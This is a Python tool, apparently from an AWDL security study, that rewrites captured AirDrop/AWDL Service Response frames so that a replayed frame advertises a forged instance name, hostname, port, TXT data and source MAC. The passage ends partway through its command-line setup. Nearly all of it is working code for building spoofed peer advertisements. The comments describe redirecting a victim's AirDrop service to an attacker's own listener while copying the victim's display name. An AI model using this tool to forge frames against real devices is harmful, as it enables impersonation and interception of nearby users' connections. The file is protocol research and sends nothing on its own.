#!/usr/bin/env python3
"""Rewrite the DNS-SD Service Response elements (AWDL element type 2) inside a
captured AWDL action frame, so that a replayed frame advertises an arbitrary
service instance name, hostname and port.

No transmission code here. Input is bytes, output is bytes, and every rewrite is
re-parsed from scratch and checked before it is handed back.

This is the discovery-layer companion to the election tools in this directory.
The election tools decide which device publishes the AWDL timetable; this one
decides what a device appears to be offering once that timetable is shared.

FRAME STRUCTURE
    The containing frame is the same one the election tools work on. An AWDL
    action frame is a 24-byte 802.11 management header, a 16-byte AWDL fixed
    header, then a chain of elements, so elements begin 40 bytes in. Each
    element is a type byte, a 16-bit little-endian length, and the value. This
    file's own output and its identifiers call these elements TLVs; the two
    words mean the same thing throughout.

    An election frame carries two election records, and this file preserves both
    of them byte for byte: it only ever rebuilds element 2. They are described
    here because a frame that carries service records usually carries election
    records too, and rewriting one must not disturb the other.

      Element 5, the version-1 record, 21 bytes of value: hop distance at value
      offset 3, elected leader at 5, leader metric at 11, sender metric at 15.

      Element 24, the version-2 record, 40 bytes of value: elected leader at
      value offset 0, the neighbour credited with that leader at 6, election
      counter at 12, hop distance at 16, leader metric at 20, sender metric at
      24, sender counter at 36.

    A hop distance of zero claims leadership, one records direct reception of
    the leader's own frame, and two records reception through a neighbour.

LAYOUT of element 2, derived empirically from 11685 Service Response elements in
this project's own captures, across 11 distinct source devices including two
laptops, a tablet and the Android handset. All 11685 parse with zero residue
under this model.

  frame  = [radiotap][802.11 24 B][AWDL fixed hdr 16 B][TLV][TLV]...[FCS 4 B]
  AWDL hdr = 7f 00 17 f2 | 08 10 | subtype | rsvd | phytime(4) | targettime(4)
             -- no total-length field anywhere, so a TLV may change length
                without touching any other part of the frame.
  TLV    = type(1) | length(2 LE) | value[length]

  Service Response TLV value (type 2), one DNS record per TLV:

      offset  size  field
      0       2     name_len   (little endian) == len(name) + 1
      2       n     name       n = name_len - 1
      2+n     1     dns_type   0x0c PTR, 0x10 TXT, 0x21 SRV
      3+n     2     rdlength   (little endian)
      5+n     2     always 0x0000 in all 11685 observed records
      7+n     r     rdata      r = rdlength

  NAME ENCODING. Ordinary DNS labels (len byte + bytes) interleaved with 2-byte
  compression references 0xc0|hi, lo. The references are NOT message offsets:
  they are indices into a fixed dictionary, and they do NOT terminate the name.
  The name is delimited purely by name_len. Two independent proofs from the
  corpus:
    (a) 0x000c occurs at TLV byte offsets 9, 22 and 26 in different records and
        always expands to "local";  0x000a occurs at 10 distinct offsets.
    (b) the Android handset encodes 628e13ca36d2._airdrop._tcp.local as
            0c "628e13ca36d2" c009 04 "_tcp" c00c
        while the Apple device encodes ad6d6e6e2557._airdrop._tcp.local as
            0c "ad6d6e6e2557" c007
        Same fully qualified name, different pointer values, different byte
        positions, both accepted by the same receiver.
  CONSEQUENCE: changing the length of a name breaks nothing downstream. Only
  name_len, rdlength and the enclosing TLV length need repair.

  DICTIONARY. Every reference value occurring anywhere in the 11685 records,
  with the expansion each one is forced to have by logcat ground truth:
      0x0000 -> the owner name of this record  (occurs 2992 times and ONLY as
                the last element of PTR rdata; Apple writes
                "8b7476fd9e78" <0x0000> under owner _airdrop._tcp.local)
      0x0007 -> _airdrop._tcp.local     (n=2634)
      0x0009 -> _airdrop                (n=2712)
      0x000a -> _tcp.local              (n=6339)
      0x000c -> local                   (n=6606)

  ENCODING IS NOT CANONICAL, and this matters. Apple and Google encode the same
  fully qualified name differently and the same receiver accepts both:
      Apple device  ad6d6e6e2557 <0x0007>
      handset       628e13ca36d2 <0x0009> "_tcp" <0x000c>
  So a replay does not have to match the receiver's own encoding style.

SAFETY
    This file TRANSMITS NOTHING. It opens no socket and touches no interface.
    Input is a captured frame as a file or as hex, output is bytes and text on
    stdout, so it runs anywhere.

    It does produce frames intended for replay by something else. A replayed
    Service Response advertises a service instance to every AWDL peer in range,
    not only the device under test, so check the room before transmitting
    anything derived from this tool's output. If you do transmit it, note what
    the study itself did: it injected at 1.00 dBm, 22 dB below the 23 dBm indoor
    ceiling for the channel used. This file does not set transmit power. Set it,
    verify it came down, and never raise it.

REQUIREMENTS
    Python 3, standard library only. No scapy, no third-party dependencies.
    No root, no radio, no device. One captured frame is the whole input, and
    --selftest needs not even that: it builds its own frames around one genuine
    captured record and runs in well under a second.

USAGE
    python3 awdl_sr_rewrite.py --selftest
    python3 awdl_sr_rewrite.py (--in-file FILE | --in-hex HEX) [options]

    With no input and no --selftest, the self-test is what runs.

    A realistic rewrite, pointing the AirDrop service at a different instance,
    host and port while leaving every other service in the frame untouched:

      python3 awdl_sr_rewrite.py --in-file frame.bin \\
          --service _airdrop._tcp.local \\
          --instance a1b2c3d4e5f6 --hostname my-host --port 8770 \\
          --out-file rewritten.bin

    The frame is expected to be the 802.11 frame onwards, radiotap already
    stripped, with its trailing checksum still attached. The trailer length is
    not a constant across vendors, so it is measured rather than assumed; pass
    --no-fcs for a frame that has none. Exits 0 when the rewritten frame
    verifies and 1 when it does not.
"""

import argparse
import struct
import sys

SR_TLV = 0x02
PTR, TXT, SRV = 0x0C, 0x10, 0x21
DOT11_HDR = 24
AWDL_HDR = 16
AWDL_MAGIC = bytes.fromhex("7f0017f2")
AWDL_BSSID = bytes.fromhex("002500ff9473")
FCS_LEN = 4

SELF_REF = 0x0000            # "the owner name of this record"
DICT = {0x0007: "_airdrop._tcp.local", 0x0009: "_airdrop",
        0x000A: "_tcp.local", 0x000C: "local"}


class SRError(Exception):
    """A Service Response record or its containing frame does not add up.

    Raised rather than recovering, everywhere. Nothing here is ever rescued by
    stepping forward a byte and trying again: a record that does not account for
    every one of its bytes is not a record, and treating it as one is how a port
    number gets reported as a device name.
    """
    pass


# ---------------------------------------------------------------- name codec

def name_decode(buf, start, nbytes):
    """Decode a DNS name that must occupy exactly nbytes.

    buf     the bytes containing the name.
    start   where the name begins.
    nbytes  its declared length, from the name_len field less the type byte.

    Returns a list of ('LBL', bytes), ('REF', int) and ('ROOT', 0) parts,
    covering exactly nbytes. Raises SRError if a label or a compression
    reference straddles the end, if a reserved label code appears, or if the
    name does not land exactly on its declared length.

    A reference is 0xC0|hi, lo with the top two bits masked off. It is an index
    into the fixed dictionary above, not a message offset, and it does not
    terminate the name.
    """
    parts, i, end = [], start, start + nbytes
    while i < end:
        c = buf[i]
        if c & 0xC0 == 0xC0:
            if i + 2 > end:
                raise SRError("compression reference straddles end of name")
            parts.append(("REF", struct.unpack_from(">H", buf, i)[0] & 0x3FFF))
            i += 2
        elif c & 0xC0:
            raise SRError("reserved label code 0x%02x" % c)
        elif c == 0:
            parts.append(("ROOT", 0))
            i += 1
        else:
            if i + 1 + c > end:
                raise SRError("label straddles end of name")
            parts.append(("LBL", buf[i + 1:i + 1 + c]))
            i += 1 + c
    if i != end:
        raise SRError("name did not land exactly on its declared length")
    return parts


def name_encode(parts):
    """Encode the parts list from name_decode back to wire bytes.

    parts  the list of ('LBL', bytes) / ('REF', int) / ('ROOT', 0) parts.

    Returns bytes. A reference is written back as 0xC000 | value, big-endian, a
    root as a single zero byte, and a label as a length byte followed by its
    bytes. Raises SRError on a label outside 1 to 63 bytes.

    The encoding round-trips byte for byte, which the self-test requires of a
    genuine captured record.
    """
    out = bytearray()
    for kind, val in parts:
        if kind == "REF":
            out += struct.pack(">H", 0xC000 | val)
        elif kind == "ROOT":
            out += b"\x00"
        else:
            if not 1 <= len(val) <= 63:
                raise SRError("label must be 1..63 bytes, got %d" % len(val))
            out += bytes([len(val)]) + val
    return bytes(out)


def name_text(parts, owner=None):
    """Render a decoded name as readable dotted text.

    parts  the parts list from name_decode.
    owner  the record's own name parts, needed to expand the 0x0000
           self-reference. Without it, that reference renders as "<owner>".

    Returns a string. A reference not in the dictionary renders as
    "<ref:0xNNNN>" rather than being dropped, so an unrecognised value is
    visible instead of silently changing the meaning of a name.
    """
    out = []
    for k, v in parts:
        if k == "ROOT":
            continue
        if k == "LBL":
            out.append(v.decode("utf-8", "replace"))
        elif v == SELF_REF:
            out.append(name_text(owner) if owner is not None else "<owner>")
        else:
            out.append(DICT.get(v, "<ref:0x%04x>" % v))
    return ".".join(out)


# ---------------------------------------------------------------- TLV walking

def detect_trailer(frame, tlv_start=DOT11_HDR + AWDL_HDR):
    """Measure how many trailing bytes follow the last element.

    frame      the 802.11 frame onwards.
    tlv_start  where the element chain begins, 40 by default.

    Returns the trailer length in bytes. Raises SRError if no candidate makes
    the chain close exactly.

    Not a constant across vendors: in this project's captures every Android and
    other source leaves 4, the 802.11 checksum, and the Apple tablet leaves 6.
    Guessing wrong shifts every length by two and every record then fails to
    parse, so the candidates are tried in order of observed frequency and the
    first that closes the chain exactly is taken.
    """
    for n in (4, 6, 0, 2, 3, 8):
        try:
            list(tlv_walk(frame, tlv_start, fcs=n))
            return n
        except SRError:
            continue
    raise SRError("no trailer length makes the TLV chain close exactly")


def tlv_walk(frame, tlv_start=DOT11_HDR + AWDL_HDR, fcs=FCS_LEN):
    """Walk the element chain, stopping exactly at the trailer.

    frame      the 802.11 frame onwards.
    tlv_start  where the chain begins, 40 by default: 24 of 802.11 header plus
               16 of AWDL fixed header.
    fcs        the trailer length measured by detect_trailer.

    Yields (type, offset_of_type_byte, length, value), offsets absolute within
    the frame. Raises SRError if any declared length overruns the trailer, or if
    the chain ends short of it: both mean the chain is not what it claims to be,
    and neither is recoverable.
    """
    i, end = tlv_start, len(frame) - fcs
    while i + 3 <= end:
        t = frame[i]
        (ln,) = struct.unpack_from("<H", frame, i + 1)
        if i + 3 + ln > end:
            raise SRError("TLV type %d at %d overruns the frame" % (t, i))
        yield t, i, ln, frame[i + 3:i + 3 + ln]
        i += 3 + ln
    if i != end:
        raise SRError("TLV chain ends %d bytes short of the FCS" % (end - i))


# ------------------------------------------------------------ record codec

class SRRecord(object):
    """One DNS record out of one Service Response element.

    name      the owner name, as the parts list from name_decode
    dns_type  0x0c PTR, 0x10 TXT, 0x21 SRV
    pad       the two bytes after rdlength, 0x0000 in all 11685 observed records
              and preserved verbatim rather than assumed
    rdata     the record data, uninterpreted until a typed accessor is used
    tlv_off   where the element was found, for reporting only

    Round-trips byte for byte: build() on a record parsed from the wire returns
    the original bytes, and the self-test requires that of a genuine captured
    record.
    """

    __slots__ = ("name", "dns_type", "pad", "rdata", "tlv_off")

    def __init__(self, name, dns_type, pad, rdata, tlv_off=None):
        self.name, self.dns_type = name, dns_type
        self.pad, self.rdata, self.tlv_off = pad, rdata, tlv_off

    @classmethod
    def parse(cls, v, tlv_off=None):
        """Parse one Service Response element value into a record.

        v        the element value bytes.
        tlv_off  where the element was found, kept for reporting.

        Returns an SRRecord. Raises SRError if the value is shorter than the
        seven fixed bytes, if name_len is zero or runs past the end, if
        rdlength runs past the end, or if the record does not fill its element
        exactly. Layout, from value offset 0: name_len (u16 LE, the name length
        plus one), the name, the DNS type byte, rdlength (u16 LE), two bytes of
        padding, then rdata.
        """
        if len(v) < 7:
            raise SRError("Service Response TLV shorter than 7 bytes")
        (nlf,) = struct.unpack_from("<H", v, 0)
        if nlf < 1:
            raise SRError("name_len field is zero")
        n = nlf - 1
        if 2 + n + 5 > len(v):
            raise SRError("name_len %d exceeds the TLV" % nlf)
        name = name_decode(v, 2, n)
        e = 2 + n
        dns_type = v[e]
        (rdlength,) = struct.unpack_from("<H", v, e + 1)
        pad = v[e + 3:e + 5]
        rdata = v[e + 5:e + 5 + rdlength]
        if len(rdata) != rdlength:
            raise SRError("rdlength %d exceeds the TLV" % rdlength)
        if 2 + n + 5 + rdlength != len(v):
            raise SRError("record does not fill its TLV: %d declared vs %d actual"
                          % (2 + n + 5 + rdlength, len(v)))
        return cls(name, dns_type, pad, rdata, tlv_off)

    def build(self):
        """Serialise back to element value bytes, recomputing both length fields.

        name_len and rdlength are derived from what is actually there, which is
        why a name may change length freely: only these two fields and the
        enclosing element length need repair, and rewrite_frame writes the last
        of them. Returns bytes.
        """
        nb = name_encode(self.name)
        return (struct.pack("<H", len(nb) + 1) + nb + bytes([self.dns_type])
                + struct.pack("<H", len(self.rdata)) + self.pad + self.rdata)

    # -- typed accessors -------------------------------------------------
    def srv(self):
        """(priority, weight, port, target_parts) for an SRV, else None.

        The three 16-bit fields at rdata offsets 0, 2 and 4 are BIG endian,
        unlike every length field in AWDL itself; the target name follows at
        offset 6.
        """
        if self.dns_type != SRV:
            return None
        pri, wt, port = struct.unpack_from(">HHH", self.rdata, 0)
        return pri, wt, port, name_decode(self.rdata, 6, len(self.rdata) - 6)

    def set_srv(self, pri, wt, port, target_parts):
        """Replace an SRV's rdata: three big-endian 16-bit fields then the target."""
        self.rdata = struct.pack(">HHH", pri, wt, port) + name_encode(target_parts)

    def ptr_target(self):
        """The instance name a PTR points at, as a parts list, else None."""
        return name_decode(self.rdata, 0, len(self.rdata)) if self.dns_type == PTR else None

    def set_ptr_target(self, parts):
        """Replace a PTR's rdata with an encoded name."""
        self.rdata = name_encode(parts)

    def txt_pairs(self):
        """The key-value strings of a TXT, each a length byte then bytes, else None."""
        if self.dns_type != TXT:
            return None
        out, i = [], 0
        while i < len(self.rdata):
            L = self.rdata[i]
            out.append(self.rdata[i + 1:i + 1 + L])
            i += 1 + L
        return out

    def set_txt_pairs(self, items):
        """Replace a TXT's rdata. Raises SRError on any string over 255 bytes."""
        b = bytearray()
        for s in items:
            if len(s) > 255:
                raise SRError("TXT string over 255 bytes")
            b += bytes([len(s)]) + s
        self.rdata = bytes(b)

    def __repr__(self):
        t = {PTR: "PTR", TXT: "TXT", SRV: "SRV"}.get(self.dns_type,
                                                     "0x%02x" % self.dns_type)
        return "<%s %s>" % (t, name_text(self.name))


def _sub_first_label(parts, new_label):
    """Replace the first ordinary label, keeping every compression reference.

    parts      a parts list from name_decode.
    new_label  the replacement label, as bytes.

    Returns a new parts list. Raises SRError if the name has no literal label to
    replace, which means it is entirely compression references and the instance
    cannot be changed without changing what the references mean.

    Only the first label is touched, because in a service instance name the
    first label is the instance and everything after it is the service type.
    """
    out, done = [], False
    for k, v in parts:
        if k == "LBL" and not done:
            out.append(("LBL", new_label))
            done = True
        else:
            out.append((k, v))
    if not done:
        raise SRError("name has no literal label to replace: %s" % name_text(parts))
    return out


# ---------------------------------------------------------------- rewriting

def service_of(rec):
    """The service type a record belongs to, e.g. '_airdrop._tcp.local'.

    rec  an SRRecord. Returns a string.

    A PTR's owner name IS the service type. For an SRV or a TXT the owner is the
    instance name, so the first label is dropped and what remains is the service
    type. This is what lets --service address one service and leave the others
    byte-identical.
    """
    if rec.dns_type == PTR:
        return name_text(rec.name)
    seen, rest = False, []
    for k, v in rec.name:
        if k == "LBL" and not seen:
            seen = True
            continue
        rest.append((k, v))
    return name_text(rest)


def rewrite_frame(frame, instance=None, hostname=None, port=None,
                  txt=None, src_mac=None, fcs=FCS_LEN, service=None):
    """Rewrite every Service Response element in `frame`.

      frame     the 802.11 frame onwards, trailer included.
      instance  new service instance label, bytes. Replaces the first label of
                an SRV or TXT owner name, and the first label of a PTR's rdata,
                so the PTR and the SRV stay in agreement.
      hostname  new first label of the SRV target, bytes.
      port      new SRV port, int.
      txt       list of bytes, replaces the TXT strings wholesale.
      src_mac   6 bytes, rewrites 802.11 addr2 at frame offsets 10 to 15. This
                is the field the receiving daemon turns into the peer's
                link-local IPv6 address.
      fcs       the trailer length, from detect_trailer.
      service   only rewrite records of this service type, leaving every other
                service byte-identical. None rewrites all of them.

    Returns the new frame as bytes. Its length may differ from the input's,
    because names may change length freely: there is no total-length field
    anywhere in an AWDL frame, so only name_len, rdlength and the enclosing
    element length need repair, and all three are recomputed.

    Raises SRError if the frame is too short, is not an action frame, does not
    carry the AWDL BSSID in addr3, does not begin with the AWDL header, if
    src_mac is not six bytes, or if the frame carries no Service Response
    element at all, which means the wrong template was supplied.
    """
    if len(frame) < DOT11_HDR + AWDL_HDR + fcs:
        raise SRError("frame too short")
    if frame[0] != 0xD0:
        raise SRError("not an 802.11 action frame (byte0=0x%02x)" % frame[0])
    if frame[16:22] != AWDL_BSSID:
        raise SRError("addr3 is not the AWDL BSSID")
    if frame[DOT11_HDR:DOT11_HDR + 4] != AWDL_MAGIC:
        raise SRError("no AWDL 7f:00:17:f2 header")

    out = bytearray(frame[:DOT11_HDR + AWDL_HDR])
    tail = frame[len(frame) - fcs:]
    touched = 0

    for t, off, ln, v in tlv_walk(frame, fcs=fcs):
        if t != SR_TLV:
            out += frame[off:off + 3 + ln]
            continue
        r = SRRecord.parse(v, off)

        # Leave other service types byte-identical. This is what lets you point
        # _airdrop at your own port while replaying the victim's
        # _appsvcprepair TXT verbatim, dnm= display name included.
        if service is not None and service_of(r) != service:
            out += frame[off:off + 3 + ln]
            touched += 1
            continue

        if r.dns_type in (SRV, TXT) and instance is not None:
            r.name = _sub_first_label(r.name, instance)
        if r.dns_type == PTR and instance is not None:
            r.set_ptr_target(_sub_first_label(r.ptr_target(), instance))
        if r.dns_type == SRV and (hostname is not None or port is not None):
            pri, wt, oldport, target = r.srv()
            if hostname is not None:
                target = _sub_first_label(target, hostname)
            r.set_srv(pri, wt, oldport if port is None else port, target)
        if r.dns_type == TXT and txt is not None:
            r.set_txt_pairs(txt)

        nv = r.build()
        out += bytes([SR_TLV]) + struct.pack("<H", len(nv)) + nv
        touched += 1

    if touched == 0:
        raise SRError("no Service Response TLVs in this frame; wrong template")
    if src_mac is not None:
        if len(src_mac) != 6:
            raise SRError("src_mac must be 6 bytes")
        out[10:16] = src_mac
    return bytes(out) + tail


# ---------------------------------------------------------------- verification

def verify(frame, expect_instance=None, expect_hostname=None, expect_port=None,
           fcs=FCS_LEN, verbose=True, expect_service=None):
    """Re-parse a frame from scratch and check every invariant a receiver enforces.

      frame            the frame to check, normally the OUTPUT of rewrite_frame.
      expect_instance  require this instance label everywhere, bytes, or None.
      expect_hostname  require this SRV target label, bytes, or None.
      expect_port      require this SRV port, or None.
      fcs              the trailer length.
      verbose          print the report as well as returning it.
      expect_service   apply the expectations only to this service type.

    Returns (ok, report), report being a list of lines. Raises nothing: a frame
    it cannot parse is reported as a failure.

    Checks: the frame is an action frame carrying the AWDL BSSID and the AWDL
    header; the element chain terminates exactly on the trailer; every record
    round-trips byte for byte through build(); the two padding bytes are noted
    if they are not 0x0000; and every PTR target owns a matching SRV.

    That last rule is not cosmetic. The receiving daemon logs, verbatim:

        ExtractServiceError { svc_name: _appsvcprepair._tcp.local,
                              ptr_instance_dname: SrDnsName("iPad"),
                              kind: NoMatchingSrv }

    A PTR whose instance has no matching SRV is dropped, so a rewrite that
    updates the SRV but not the PTR produces nothing at the receiver.

    DNS names are case insensitive but the receiver's matcher may not be: the
    one NoMatchingSrv observed in this project's logs is a PTR naming "iPad"
    against an SRV owned by "ipad". Matching here is case insensitive, and any
    difference of case is reported as a loud warning rather than silently
    accepted.
    """
    rep, ok = [], True

    def bad(m):
        nonlocal ok
        ok = False
        rep.append("FAIL " + m)

    try:
        if frame[0] != 0xD0:
            bad("byte 0 is 0x%02x, not an action frame" % frame[0])
        if frame[16:22] != AWDL_BSSID:
            bad("addr3 is not the AWDL BSSID")
        if frame[DOT11_HDR:DOT11_HDR + 4] != AWDL_MAGIC:
            bad("AWDL magic missing")
        rep.append("src MAC (becomes the victim's peer address) = %s"
                   % frame[10:16].hex(":"))

        tlvs = list(tlv_walk(frame, fcs=fcs))
        rep.append("TLV chain: %d TLVs, terminates exactly on the %d-byte FCS"
                   % (len(tlvs), fcs))

        recs, ptr_inst, srv_owner = [], {}, {}
        for t, off, ln, v in tlvs:
            if t != SR_TLV:
                continue
            r = SRRecord.parse(v, off)
            if r.build() != v:
                bad("record at %d does not round-trip byte-for-byte" % off)
            if r.pad != b"\x00\x00":
                rep.append("note: 2 bytes after rdlength are %s, not 0000"
                           % r.pad.hex())
            recs.append(r)
            txt = name_text(r.name)
            if r.dns_type == PTR:
                # a bare instance label is implicitly under the record's owner;
                # a trailing 0x0000 self-reference says so explicitly.
                tgt = name_text(r.ptr_target(), owner=r.name)
                if "." not in tgt:
                    tgt = "%s.%s" % (tgt, txt)
                ptr_inst.setdefault(txt, []).append(tgt)
                rep.append("  PTR %s -> %s" % (txt, tgt))
            elif r.dns_type == SRV:
                pri, wt, port, target = r.srv()
                srv_owner[txt] = port
                rep.append("  SRV %s -> %s:%d" % (txt, name_text(target), port))
                inscope = expect_service is None or service_of(r) == expect_service
                if expect_hostname is not None and inscope:
                    got = next((v2 for k, v2 in target if k == "LBL"), b"")
                    if got != expect_hostname:
                        bad("SRV target label %r != expected %r" % (got, expect_hostname))
                if expect_port is not None and inscope and port != expect_port:
                    bad("SRV port %d != expected %d" % (port, expect_port))
            elif r.dns_type == TXT:
                rep.append("  TXT %s = %s"
                           % (txt, b"|".join(r.txt_pairs()).decode("utf-8", "replace")))

        if not recs:
            bad("no Service Response records survived the rewrite")

        # PTR/SRV coherence: every PTR target must own an SRV.
        # DNS names are case insensitive, but mosey's matcher may not be: the
        # one NoMatchingSrv in our logs is PTR "iPad" against SRV "ipad".
        # Match case insensitively, and warn loudly on any case difference.
        ci = {k.lower(): k for k in srv_owner}
        for svc, targets in ptr_inst.items():
            for fq in targets:
                if fq.lower() not in ci:
                    bad("NoMatchingSrv: PTR under %r names instance %r but no "
                        "SRV has that name (have %s)" % (svc, fq, list(srv_owner)))
                elif ci[fq.lower()] != fq:
                    rep.append("WARN case differs: PTR %r vs SRV %r. The only "
                               "NoMatchingSrv in our logs is exactly this "
                               "(PTR 'iPad' vs SRV 'ipad'); normalise the case."
                               % (fq, ci[fq.lower()]))

        if expect_instance is not None:
            want = expect_instance.decode("utf-8", "replace")
            recs = [r for r in recs
                    if expect_service is None or service_of(r) == expect_service]
            for r in recs:
                first = next((v2 for k, v2 in r.name if k == "LBL"), None)
                if r.dns_type in (SRV, TXT) and first != expect_instance:
                    bad("owner label %r != expected %r" % (first, expect_instance))
                if r.dns_type == PTR:
                    pt = next((v2 for k, v2 in r.ptr_target() if k == "LBL"), None)
                    if pt != expect_instance:
                        bad("PTR target %r != expected %r" % (pt, expect_instance))
            rep.append("instance label is %r in all %d records" % (want, len(recs)))
    except SRError as e:
        bad("parse: %s" % e)
    except Exception as e:  # noqa: BLE001
        bad("unexpected: %r" % e)

    if verbose:
        print("\n".join(rep))
        print("VERIFY: " + ("PASS" if ok else "FAIL"))
    return ok, rep


# ---------------------------------------------------------------- self-test

# A genuine Service Response element value captured off the Android handset: an
# SRV record for 628e13ca36d2._airdrop._tcp.local pointing at its own hostname
# on port 34339. Kept verbatim because the self-test's first and strongest check
# is that this exact record round-trips byte for byte, which no synthetic record
# could establish.
PIXEL_SR_SRV = bytes.fromhex(
    "17000c363238653133636133366432c009045f746370c00c2119000000000000"
    "00862310416e64726f69645f364b4b304f494634c00c")


def _fake_frame(records):
    """Build a minimal but structurally exact AWDL frame around some records.

    records  a list of already-serialised Service Response element values.

    Returns bytes: a 24-byte 802.11 header with the AWDL BSSID in addr3, the
    16-byte AWDL fixed header, one 40-byte element standing in for an election
    record so the chain is realistic, then one element 2 per record, then four
    trailing bytes standing in for the checksum.
    """
    f = bytearray()
    f += bytes([0xD0, 0x00, 0x00, 0x00])
    f += b"\xff" * 6                       # addr1
    f += bytes.fromhex("020202020202")     # addr2
    f += AWDL_BSSID                        # addr3
    f += b"\x00\x00"                       # seq
    f += AWDL_MAGIC + bytes.fromhex("0810") + b"\x03\x00" + b"\x00" * 8
    f += bytes([0x18]) + struct.pack("<H", 40) + b"\x00" * 40   # an election TLV
    for v in records:
        f += bytes([SR_TLV]) + struct.pack("<H", len(v)) + v
    f += b"\xde\xad\xbe\xef"               # FCS
    return bytes(f)


def selftest():
    """Run every offline check. No radio, no device, well under a second.

    Four groups, in order: a genuine captured record must round-trip byte for
    byte; a rewrite to a LONGER instance name with a new host and port must
    verify; rewrites to a shorter and to an identical-length name must verify,
    proving that name length is free; and four negative tests in which the
    verifier is REQUIRED to reject its input, namely a corrupted element length,
    a corrupted name_len, and a PTR naming an instance no SRV owns.

    Returns None. Raises AssertionError on any failure, which is what makes a
    failing self-test a non-zero exit rather than a line of output nobody reads.
    """
    print("=" * 70)
    print("1. parse the real captured Pixel SRV record")
    print("=" * 70)
    r = SRRecord.parse(PIXEL_SR_SRV)
    pri, wt, port, target = r.srv()
    print("   name   :", name_text(r.name))
    print("   target :", name_text(target), "port", port)
    assert name_text(r.name) == "628e13ca36d2._airdrop._tcp.local"
    assert name_text(target) == "Android_6KK0OIF4.local"
    assert port == 34339
    assert r.build() == PIXEL_SR_SRV, "round trip must be byte exact"
    print("   round-trip byte-exact: OK")

    print()
    print("=" * 70)
    print("2. rewrite to a LONGER instance name and a different host and port")
    print("=" * 70)
    ptr = SRRecord(name_decode(bytes.fromhex("c009045f746370c00c"), 0, 9),
                   PTR, b"\x00\x00",
                   name_encode([("LBL", b"628e13ca36d2")]))
    txt = SRRecord(r.name, TXT, b"\x00\x00",
                   bytes([9]) + b"flags=489")
    frame = _fake_frame([ptr.build(), PIXEL_SR_SRV, txt.build()])
    ok, _ = verify(frame, expect_instance=b"628e13ca36d2", verbose=False)
    print("   template verifies before rewrite:", ok)
    assert ok

    new_inst = b"a-much-longer-fabricated-instance-name"
    out = rewrite_frame(frame, instance=new_inst,
                        hostname=b"attacker-host", port=1337,
                        txt=[b"flags=489"],
                        src_mac=bytes.fromhex("0a0b0c0d0e0f"))
    print("   frame %d -> %d bytes (delta %+d)" % (len(frame), len(out),
                                                   len(out) - len(frame)))
    ok, _ = verify(out, expect_instance=new_inst,
                   expect_hostname=b"attacker-host", expect_port=1337)
    assert ok

    print()
    print("=" * 70)
    print("3. rewrite to a SHORTER name, and to a name of the SAME length")
    print("=" * 70)
    for inst in (b"x", b"628e13ca36d2", b"ad6d6e6e2557"):
        out = rewrite_frame(frame, instance=inst, port=8770)
        ok, _ = verify(out, expect_instance=inst, expect_port=8770, verbose=False)
        print("   instance=%-14r delta=%+3d verify=%s"
              % (inst.decode(), len(out) - len(frame), "PASS" if ok else "FAIL"))
        assert ok

    print()
    print("=" * 70)
    print("4. negative tests: the verifier must reject broken output")
    print("=" * 70)
    bad_len = bytearray(rewrite_frame(frame, instance=b"iPadPro"))
    for t, off, ln, v in tlv_walk(bytes(bad_len)):
        if t == SR_TLV:
            struct.pack_into("<H", bad_len, off + 1, ln + 1)   # corrupt TLV length
            break
    ok, _ = verify(bytes(bad_len), verbose=False)
    print("   corrupted TLV length      -> verify %s" % ("PASS" if ok else "FAIL (correct)"))
    assert not ok

    bad_nlf = bytearray(rewrite_frame(frame, instance=b"iPadPro"))
    for t, off, ln, v in tlv_walk(bytes(bad_nlf)):
        if t == SR_TLV:
            struct.pack_into("<H", bad_nlf, off + 3, struct.unpack_from("<H", bad_nlf, off + 3)[0] + 2)
            break
    ok, _ = verify(bytes(bad_nlf), verbose=False)
    print("   corrupted name_len        -> verify %s" % ("PASS" if ok else "FAIL (correct)"))
    assert not ok

    # PTR says one instance, SRV says another: the NoMatchingSrv condition.
    inc = bytearray()
    p2 = SRRecord(ptr.name, PTR, b"\x00\x00", name_encode([("LBL", b"wrong-name")]))
    inc = _fake_frame([p2.build(), PIXEL_SR_SRV, txt.build()])
    ok, rep = verify(inc, verbose=False)
    print("   PTR/SRV mismatch          -> verify %s" % ("PASS" if ok else "FAIL (correct)"))
    print("     ", [l for l in rep if "NoMatchingSrv" in l][0][:90])
    assert not ok

    print()
    print("ALL SELF-TESTS PASSED")


def main():
    """Parse the command line, rewrite one frame, verify the result.

    Returns 0 when the rewritten frame verifies and 1 when it does not, so a
    failed rewrite is visible to a shell script. With --selftest, or with no
    input given at all, the self-test runs instead and returns 0.
    """
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--selftest", action="store_true",
                    help="run the offline checks and exit. No radio and no "
                         "input file needed. Also what runs when neither "
                         "--in-file nor --in-hex is given.")
    ap.add_argument("--in-hex",
                    help="the input frame as a hex string, 802.11 header "
                         "onwards, trailing checksum included. Radiotap must "
                         "already be stripped. Use this for a frame pasted out "
                         "of a packet analyser; use --in-file for one on disk.")
    ap.add_argument("--in-file",
                    help="the input frame as a raw binary file, same content as "
                         "--in-hex. This is the file matrix.py writes as "
                         "Vn_frame.bin.")
    ap.add_argument("--instance",
                    help="the new service instance label, e.g. an AirDrop "
                         "identifier. Default none, meaning the instance is "
                         "left alone. It replaces the first label of the SRV "
                         "and TXT owner names and of the PTR target together, "
                         "so the records stay coherent; changing only some of "
                         "them makes the receiver drop the service.")
    ap.add_argument("--hostname",
                    help="the new first label of the SRV target, the host a "
                         "peer would connect to. Default none, meaning it is "
                         "left alone.")
    ap.add_argument("--port", type=int,
                    help="the new SRV port. Default none, meaning the "
                         "template's own port is kept. This is the port a peer "
                         "would connect to, so it is the field to change when "
                         "pointing a service at your own listener.")
    ap.add_argument("--txt", action="append", default=None,
                    help="one TXT string, repeatable. Default none, which keeps "
                         "the template's TXT records verbatim. Giving any value "
                         "replaces the whole TXT record, so pass every string "
                         "you want to keep.")
    ap.add_argument("--src-mac",
                    help="rewrite 802.11 addr2, the transmitter address, at "
                         "frame offsets 10 to 15. Default none, which keeps the "
                         "template's. This is the field the receiving daemon "
                         "turns into the peer's link-local IPv6 address, so set "
                         "it when the address matters to the experiment.")
    ap.add_argument("--service", help="only rewrite this service type, "
                                      "e.g. _airdrop._tcp.local. Default none, "
                                      "meaning every Service Response record in "
                                      "the frame is rewritten. Set it to change "
                                      "one service while replaying every other "
                                      "service in the frame byte for byte.")
    ap.add_argument("--no-fcs", action="store_true",
                    help="the input frame has no trailing checksum. Off by "
                         "default, in which case the trailer length is measured "
                         "rather than assumed, because it is not constant "
                         "across vendors. Pass it for a frame you know is bare.")
    ap.add_argument("--out-file",
                    help="write the rewritten frame here as raw bytes. Default "
